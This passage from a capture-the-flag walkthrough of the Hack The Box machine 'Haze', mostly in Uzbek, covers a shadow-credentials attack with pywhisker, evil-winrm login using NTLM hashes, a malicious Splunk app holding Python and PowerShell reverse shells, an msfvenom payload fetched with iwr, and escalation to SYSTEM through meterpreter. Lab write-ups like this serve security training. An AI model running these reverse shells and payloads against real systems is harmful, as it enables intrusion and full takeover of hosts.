          'S-1-5-83-0': 'NT VIRTUAL MACHINE\Virtual Machines',
         /usr/share/doc/python3-impacket/examples/dacledit.py:110: SyntaxWarning: invalid escape sequence '\P'
          'S-1-5-32-554': 'BUILTIN\Pre-Windows 2000 Compatible Access',
         /usr/share/doc/python3-impacket/examples/dacledit.py:111: SyntaxWarning: invalid escape sequence '\R'
          'S-1-5-32-555': 'BUILTIN\Remote Desktop Users',
         /usr/share/doc/python3-impacket/examples/dacledit.py:112: SyntaxWarning: invalid escape sequence '\I'
          'S-1-5-32-557': 'BUILTIN\Incoming Forest Trust Builders',
         /usr/share/doc/python3-impacket/examples/dacledit.py:114: SyntaxWarning: invalid escape sequence '\P'
          'S-1-5-32-558': 'BUILTIN\Performance Monitor Users',
         /usr/share/doc/python3-impacket/examples/dacledit.py:115: SyntaxWarning: invalid escape sequence '\P'
          'S-1-5-32-559': 'BUILTIN\Performance Log Users',
         /usr/share/doc/python3-impacket/examples/dacledit.py:116: SyntaxWarning: invalid escape sequence '\W'
          'S-1-5-32-560': 'BUILTIN\Windows Authorization Access Group',
         /usr/share/doc/python3-impacket/examples/dacledit.py:117: SyntaxWarning: invalid escape sequence '\T'
          'S-1-5-32-561': 'BUILTIN\Terminal Server License Servers',
         /usr/share/doc/python3-impacket/examples/dacledit.py:118: SyntaxWarning: invalid escape sequence '\D'
          'S-1-5-32-562': 'BUILTIN\Distributed COM Users',
         /usr/share/doc/python3-impacket/examples/dacledit.py:119: SyntaxWarning: invalid escape sequence '\C'
          'S-1-5-32-569': 'BUILTIN\Cryptographic Operators',
         /usr/share/doc/python3-impacket/examples/dacledit.py:120: SyntaxWarning: invalid escape sequence '\E'
          'S-1-5-32-573': 'BUILTIN\Event Log Readers',
         /usr/share/doc/python3-impacket/examples/dacledit.py:121: SyntaxWarning: invalid escape sequence '\C'
          'S-1-5-32-574': 'BUILTIN\Certificate Service DCOM Access',
         /usr/share/doc/python3-impacket/examples/dacledit.py:122: SyntaxWarning: invalid escape sequence '\R'
          'S-1-5-32-575': 'BUILTIN\RDS Remote Access Servers',
         /usr/share/doc/python3-impacket/examples/dacledit.py:123: SyntaxWarning: invalid escape sequence '\R'




Haze                                                                                                                       15

## Page 16

'S-1-5-32-576': 'BUILTIN\RDS Endpoint Servers',
        /usr/share/doc/python3-impacket/examples/dacledit.py:124: SyntaxWarning: invalid escape sequence '\R'
         'S-1-5-32-577': 'BUILTIN\RDS Management Servers',
        /usr/share/doc/python3-impacket/examples/dacledit.py:125: SyntaxWarning: invalid escape sequence '\H'
         'S-1-5-32-578': 'BUILTIN\Hyper-V Administrators',
        /usr/share/doc/python3-impacket/examples/dacledit.py:126: SyntaxWarning: invalid escape sequence '\A'
         'S-1-5-32-579': 'BUILTIN\Access Control Assistance Operators',
        /usr/share/doc/python3-impacket/examples/dacledit.py:127: SyntaxWarning: invalid escape sequence '\R'
          'S-1-5-32-580': 'BUILTIN\Remote Management Users',
        Impacket v0.12.0 - Copyright Fortra, LLC and its affiliated companies

        [*] DACL backed up to dacledit-20250329-180435.bak
        [*] DACL modified successfully!




       pywhisker.py dan foydalanamiz



          https://github.com/ShutdownRepo/pywhisker




        ┌──(venv)─(kali   ㉿kali)-[~/…/HTB/Haze/pywhisker/pywhisker]
        └─$ python3 pywhisker.py -d haze.htb -u "Haze-IT-Backup$" -H "0926f5e64d85018a506ecadff3df4f95":"735c02
        c6b2dc54c3c8c6891f55279ebc" --target "edward.martin" --action "add"
        [*] Searching for the target account
        [*] Target user found: CN=Edward Martin,CN=Users,DC=haze,DC=htb
        [*] Generating certificate
        [*] Certificate generated
        [*] Generating KeyCredential




Haze                                                                                                              16

## Page 17

[*] KeyCredential generated with DeviceID: 4723e9b1-4a37-1172-fb9d-d1eb66df2975
        [*] Updating the msDS-KeyCredentialLink attribute of edward.martin
        [+] Updated the msDS-KeyCredentialLink attribute of the target object
        [*] Converting PEM -> PFX with cryptography: RiINBkUx.pfx
        [+] PFX exportiert nach: RiINBkUx.pfx
        [i] Passwort für PFX: SShOyHNfLs34SAgndFjj
        [+] Saved PFX (#PKCS12) certificate & key at path: RiINBkUx.pfx
        [*] Must be used with password: SShOyHNfLs34SAgndFjj
        [*] A TGT can now be obtained with https://github.com/dirkjanm/PKINITtools

        ┌──(venv)─(kali   ㉿kali)-[~/…/HTB/Haze/pywhisker/pywhisker]
        └─$ python3 pywhisker.py -d haze.htb -u "Haze-IT-Backup$" -H "0926f5e64d85018a506ecadff3df4f95":"735c02
        c6b2dc54c3c8c6891f55279ebc" --target "edward.martin" --action "info" --device-id 4723e9b1-4a37-1172-fb9d-d1
        eb66df2975
        [*] Searching for the target account
        [*] Target user found: CN=Edward Martin,CN=Users,DC=haze,DC=htb
        [+] Found device Id
        <KeyCredential structure at 0x7faa2d64e0f0>
         | Owner: CN=Edward Martin,CN=Users,DC=haze,DC=htb
         | Version: 0x200
         | KeyID: IviFPb/wwdUh53UH+fGdwoGInRQ48tTRprA4O/gv2nA=
         | KeyHash: 6a97ce5142c80bb23afc87e9af501a486cca84ca457977d2bbed64849e1bb8b5
         | RawKeyMaterial: <dsinternals.common.cryptography.RSAKeyMaterial.RSAKeyMaterial object at 0x7faa2d64db50
        >
         | | Exponent (E): 65537
         | | Modulus (N): 0xea83eecdb7e534d288ec9ac838b098da752a3ca49fb57df7e16973925250fe6dedee041e457d2
        4ab776733dc4af0bf8d3e26a76e8a7f50427ac7cec99eeb685ecff8ccc97d3ce8d42db1ec1d13515e9427773e9495a6
        2ffc5570d35c5d7e0ccc2019b8dfbb64c3955467a515eb2386bf5db3a0605113f9510d39308f648b64a5505baa933d
        df929359b21bc708a24b2c01dc26e7543f3dd2c2f56fdc3e78325e9106a1fb2888268d0edd86eb7e7204ecbeea4c41
        56963bed45ca348a87412999ff2beb4c8824daec22d89051b4591981fdf144b59ef6162d4499ca774ea3c818b698cf5
        aa1c20b141fbc61ecbf014f5c294268e04c422b54d2cac42ebe022565
         | | Prime1 (P): 0x0
         | | Prime2 (Q): 0x0
         | Usage: KeyUsage.NGC
         | LegacyUsage: None
         | Source: KeySource.AD
         | DeviceId: 4723e9b1-4a37-1172-fb9d-d1eb66df2975
         | CustomKeyInfo: <CustomKeyInformation at 0x7faa2d65d590>
         | | Version: 1
         | | Flags: KeyFlags.NONE
         | | VolumeType: None
         | | SupportsNotification: None
         | | FekKeyVersion: None
         | | Strength: None
         | | Reserved: None
         | | EncodedExtendedCKI: None
         | LastLogonTime (UTC): 2025-03-29 22:34:05.059959
         | CreationTime (UTC): 2025-03-29 22:34:05.059959


       1. Sertifikat yaratish ( add action)

        python3 pywhisker.py -d haze.htb -u "Haze-IT-Backup$" -H "0926f5e64d85018a506ecadff3df4f95":"735c02c6b2




Haze                                                                                                                  17

## Page 18

dc54c3c8c6891f55279ebc" --target "edward.martin" --action "add"


       Nimani qilayapti?
          d haze.htb : Domain ( haze.htb ) ni belgiladik.


          u "Haze-IT-Backup$" : Windows Active Directory tizimida xizmat hisob raqami yoki kompyuter hisob raqami (bu yerda

          Haze-IT-Backup$ ) ni ishlatdik


          H "0926...:735c..." : NTLM Hash'larni ko‘rsatdik.

          -target "edward.martin" : Maqsadli foydalanuvchi ( edward.martin ) hisobiga hujum qilmoqdamiz.


          -action "add" : Ushbu amal edward.martin       hisobiga yangi KeyCredential (kalit) qo‘shadi.

       Natija:
          Siz Edward Martin foydalanuvchisiga yangi KeyCredential qo‘shdik.

          RiINBkUx.pfx   nomli sertifikat yaratildi, parol esa SShOyHNfLs34SAgndFjj .

          Ushbu sertifikat bilan PKINITtools yordamida Kerberos TGT olish mumkin.

       2. Ma'lumotlarni ko‘rish ( info action)


        python3 pywhisker.py -d haze.htb -u "Haze-IT-Backup$" -H "0926f5e64d85018a506ecadff3df4f95":"735c02c6b2
        dc54c3c8c6891f55279ebc" --target "edward.martin" --action "info" --device-id 4723e9b1-4a37-1172-fb9d-d1eb66
        df2975


       Nimani qilayapti?
          -action "info" : Maqsadli foydalanuvchining KeyCredential ma'lumotlarini ko‘rish uchun ishlatiladi.


          -device-id ... : Siz KeyCredential ga tegishli Device ID ni ko‘rsatyapsiz.



       Natija:
          Sizga KeyCredential haqida ko‘p ma'lumotlar ko‘rsatilmoqda, jumladan:

                 Owner : Edward Martin   (bu KeyCredential unga tegishli).

                 KeyID : Kalitning unikal identifikatori.

                 KeyHash : Hashlangan kalit.


                 RawKeyMaterial : Kalitning xom ma'lumoti (RSA kalitlar).

                 DeviceId : Siz ko‘rsatgan Device ID .


                 LastLogonTime : So‘nggi marta tizimga kirish vaqti.

                 CreationTime : KeyCredential yaratilgan vaqti.




        evil-winrm -i haze.htb -u 'edward.martin' -H '09e0b3eeb2e7a6b0d419e9ff8f4d91af'




Haze                                                                                                                          18

## Page 19

Privilage Escalation (Huquqlarni oshirish)

          https://github.com/0xjpuff/reverse_shell_splunk



       Yuklab olamiz va

                  ㉿
         ┌──(kali kali)-[~/Desktop/reverse_shell_splunk/reverse_shell_splunk/bin]
         └─$ cat rev.py
         import sys,socket,os,pty

         ip="10.10.14.x"
         port=4444
         s=socket.socket()
         s.connect((ip,int(port)))
         [os.dup2(s.fileno(),fd) for fd in (0,1,2)]
         pty.spawn('/bin/bash')

         ┌──(kali ㉿kali)-[~/Desktop/reverse_shell_splunk/reverse_shell_splunk/bin]
         └─$ cat run.ps1
         #A simple and small reverse shell. Options and help removed to save space.
         #Uncomment and change the hardcoded IP address and port number in the below line. Remove all help comments a
         s well.
         #$client = New-Object System.Net.Sockets.TCPClient('attacker_ip_here',attacker_port_here);$stream = $client.GetS
         tream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-
         Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String
         );$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback
         2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()
         $client = New-Object System.Net.Sockets.TCPClient('10.10.14.x',4444);
         $stream = $client.GetStream();
         [byte[]]$bytes = 0..65535|%{0};
         while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){
           $data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);
           $sendback = (iex $data 2>&1 | Out-String );
           $sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';
           $sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);
           $stream.Write($sendbyte,0,$sendbyte.Length);
           $stream.Flush()




Haze                                                                                                                        19

## Page 20

};
         $client.Close()


         ┌──(kali   ㉿kali)-[~/Desktop/reverse_shell_splunk]
         └─$ tar -cvzf reverse_shell_splunk.tgz reverse_shell_splunk
         reverse_shell_splunk/
         reverse_shell_splunk/bin/
         reverse_shell_splunk/bin/run.ps1
         reverse_shell_splunk/bin/run.bat
         reverse_shell_splunk/bin/rev.py
         reverse_shell_splunk/default/
         reverse_shell_splunk/default/inputs.conf

         ┌──(kali   ㉿kali)-[~/Desktop/reverse_shell_splunk]
         └─$ mv reverse_shell_splunk.tgz reverse_shell_splunk.spl

         ┌──(kali   ㉿kali)-[~/Desktop/reverse_shell_splunk]
         └─$
         total 20
         -rw-rw-r-- 1 kali kali 1810 Mar 29 23:48 README.md
         drwxrwxr-x 4 kali kali 4096 Mar 29 23:48 reverse_shell_splunk
         -rw-rw-r-- 1 kali kali 1034 Mar 30 00:40 reverse_shell_splunk.spl




       user: admin
       password
       : Sp1unkadmin@2k24

       ichiga kirgandan keyin app > manage > install app from file. keyin reverse_shell_splunk.spl upload qilamiz




Haze                                                                                                                20

## Page 21

┌──(kali ㉿kali)-[~/Desktop/reverse_shell_splunk]
       └─$ nc -lvnp 4444
       listening on [any] 4444 ...
       connect to [10.10.14.198] from (UNKNOWN) [10.10.11.61] 51701

       PS C:\Windows\system32> whoami
       haze\alexander.green
       PS C:\Windows\system32> iwr http://10.10.14.x:8000/shell.exe -OutFile C:\users\public\shell.exe

       =======================================================================

       ┌──(kali ㉿kali)-[~/Desktop/reverse_shell_splunk]
       └─$ msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=10.10.14.x LPORT=5555 -f exe -o shell.exe


       PS C:\users\public> ./shell.exe
       ==================================================================================
       msf6 > use exploit/multi/handler
       [*] Using configured payload generic/shell_reverse_tcp
       msf6 exploit(multi/handler) > set payload windows/x64/meterpreter/reverse_tcp
       payload => windows/x64/meterpreter/reverse_tcp
       msf6 exploit(multi/handler) > set LHOST 10.10.14.x
       LHOST => 10.10.14.x
       msf6 exploit(multi/handler) > set LPORT 5555
       LPORT => 5555
       msf6 exploit(multi/handler) > exploit
       [*] Started reverse TCP handler on 10.10.14.x:5555
       [*] Sending stage (203846 bytes) to 10.10.11.61
       [*] Meterpreter session 1 opened (10.10.14.x:5555 -> 10.10.11.61:51754) at 2025-03-30 00:49:33 -0400

       meterpreter >
       meterpreter > getsystem


       ...got system via technique 5 (Named Pipe Impersonation (PrintSpooler variant)).
       meterpreter >
       meterpreter > shell
       Process 4144 created.
       Channel 1 created.
       Microsoft Windows [Version 10.0.20348.3328]




Haze                                                                                                          21

## Page 22

(c) Microsoft Corporation. All rights reserved.


       C:\users\public>whoami
       whoami
       nt authority\system

       C:\users\public>cd ../administrator/desktop
       cd ../administrator/desktop

       C:\Users\Administrator\Desktop>type root.txt
       type root.txt
       900dc84bcaed8c08c3aac7ad55e86ed9

       C:\Users\Administrator\Desktop>




Haze                                                     22
